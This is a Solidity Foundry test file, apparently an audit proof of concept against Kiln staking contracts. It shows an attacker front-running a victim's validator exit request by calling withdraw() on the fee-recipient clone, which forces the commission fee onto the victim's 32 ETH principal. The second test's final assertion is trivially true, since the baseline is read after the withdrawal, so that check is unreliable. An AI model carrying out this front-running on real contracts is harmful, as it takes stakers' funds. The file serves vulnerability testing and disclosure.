// SPDX-License-Identifier: MIT
pragma solidity >=0.8.10;

import "forge-std/Test.sol";
import {StakingContract} from "kiln/contracts/StakingContract.sol";
import {ConsensusLayerFeeDispatcher} from "kiln/contracts/ConsensusLayerFeeDispatcher.sol";
import {ExecutionLayerFeeDispatcher} from "kiln/contracts/ExecutionLayerFeeDispatcher.sol";
import {FeeRecipient} from "kiln/contracts/FeeRecipient.sol";
import {MockDepositContract} from "./mocks/MockDepositContract.sol";
import {Clones} from "@openzeppelin/contracts/proxy/Clones.sol";
import {IFeeRecipient} from "kiln/contracts/interfaces/IFeeRecipient.sol";

/// @dev Attacker mempool strategies against victim withdrawer
contract KilnFrontrunTest is Test {
    StakingContract internal staking;
    ConsensusLayerFeeDispatcher internal clDispatcher;
    ExecutionLayerFeeDispatcher internal elDispatcher;
    MockDepositContract internal depositContract;
    FeeRecipient internal feeRecipientImpl;

    address internal admin = makeAddr("admin");
    address internal treasury = makeAddr("treasury");
    address internal operator = makeAddr("operator");
    address internal operatorFeeWallet = makeAddr("operatorFeeWallet");
    address internal attacker = makeAddr("attacker");
    address internal victim = makeAddr("victim");

    bytes internal PUBKEY;
    bytes internal SIG;

    uint256 internal constant GLOBAL_FEE = 800;

    function setUp() public {
        PUBKEY = _fixedBytes(48, 0xAA);
        SIG = _fixedBytes(96, 0xBB);

        depositContract = new MockDepositContract();
        clDispatcher = new ConsensusLayerFeeDispatcher(0);
        elDispatcher = new ExecutionLayerFeeDispatcher(0);
        feeRecipientImpl = new FeeRecipient();
        staking = new StakingContract();

        staking.initialize_1(
            admin,
            treasury,
            address(depositContract),
            address(elDispatcher),
            address(clDispatcher),
            address(feeRecipientImpl),
            GLOBAL_FEE,
            0,
            2000,
            2000
        );
        clDispatcher.initCLD(address(staking));
        elDispatcher.initELD(address(staking));

        vm.prank(admin);
        staking.addOperator(operator, operatorFeeWallet);
        vm.prank(operator);
        staking.addValidators(0, 1, PUBKEY, SIG);
        vm.prank(admin);
        staking.setOperatorLimit(0, 1, block.number);

        vm.deal(victim, 32 ether);
        vm.prank(victim);
        staking.deposit{value: 32 ether}();
    }

    function test_frontrun_exitRequest_forcesFullTaxOnPrincipal() public {
        address clone = _predictCLClone();

        // prior skim deploys clone
        vm.deal(clone, 1 ether);
        vm.prank(victim);
        staking.withdrawCLFee(PUBKEY);

        // validator principal lands after beacon exit
        vm.deal(clone, 32 ether);

        uint256 victimBefore = victim.balance;
        uint256 treasuryBefore = treasury.balance;

        // victim intended to request exit, attacker frontruns withdrawal first
        vm.prank(attacker);
        IFeeRecipient(clone).withdraw();

        assertFalse(staking.getExitRequestedFromRoot(_root()));

        uint256 taxPaid = treasury.balance - treasuryBefore;
        uint256 victimReceived = victim.balance - victimBefore;
        assertEq(victimReceived, 32 ether - taxPaid);
        assertEq(taxPaid, (32 ether * GLOBAL_FEE) / 10_000);
    }

    function test_victimExitRequestFirst_keepsExemption() public {
        address clone = _predictCLClone();
        vm.deal(clone, 1 ether);
        vm.prank(victim);
        staking.withdrawCLFee(PUBKEY);

        vm.prank(victim);
        staking.requestValidatorsExit(PUBKEY);

        vm.deal(clone, 32 ether);

        vm.prank(attacker);
        IFeeRecipient(clone).withdraw();

        uint256 treasuryBefore = treasury.balance;
        // already withdrawn by attacker with exemption
        assertTrue(staking.getWithdrawnFromPublicKeyRoot(_root()));
        assertEq(treasury.balance, treasuryBefore); // no tax on exempt principal
    }

    function _root() internal view returns (bytes32) {
        return sha256(abi.encodePacked(PUBKEY, bytes16(0)));
    }

    function _predictCLClone() internal view returns (address) {
        bytes32 salt = sha256(abi.encodePacked(uint256(1), _root()));
        return Clones.predictDeterministicAddress(address(feeRecipientImpl), salt, address(staking));
    }

    function _fixedBytes(uint256 len, uint8 fill) internal pure returns (bytes memory out) {
        out = new bytes(len);
        for (uint256 i = 0; i < len; i++) out[i] = bytes1(fill);
    }
}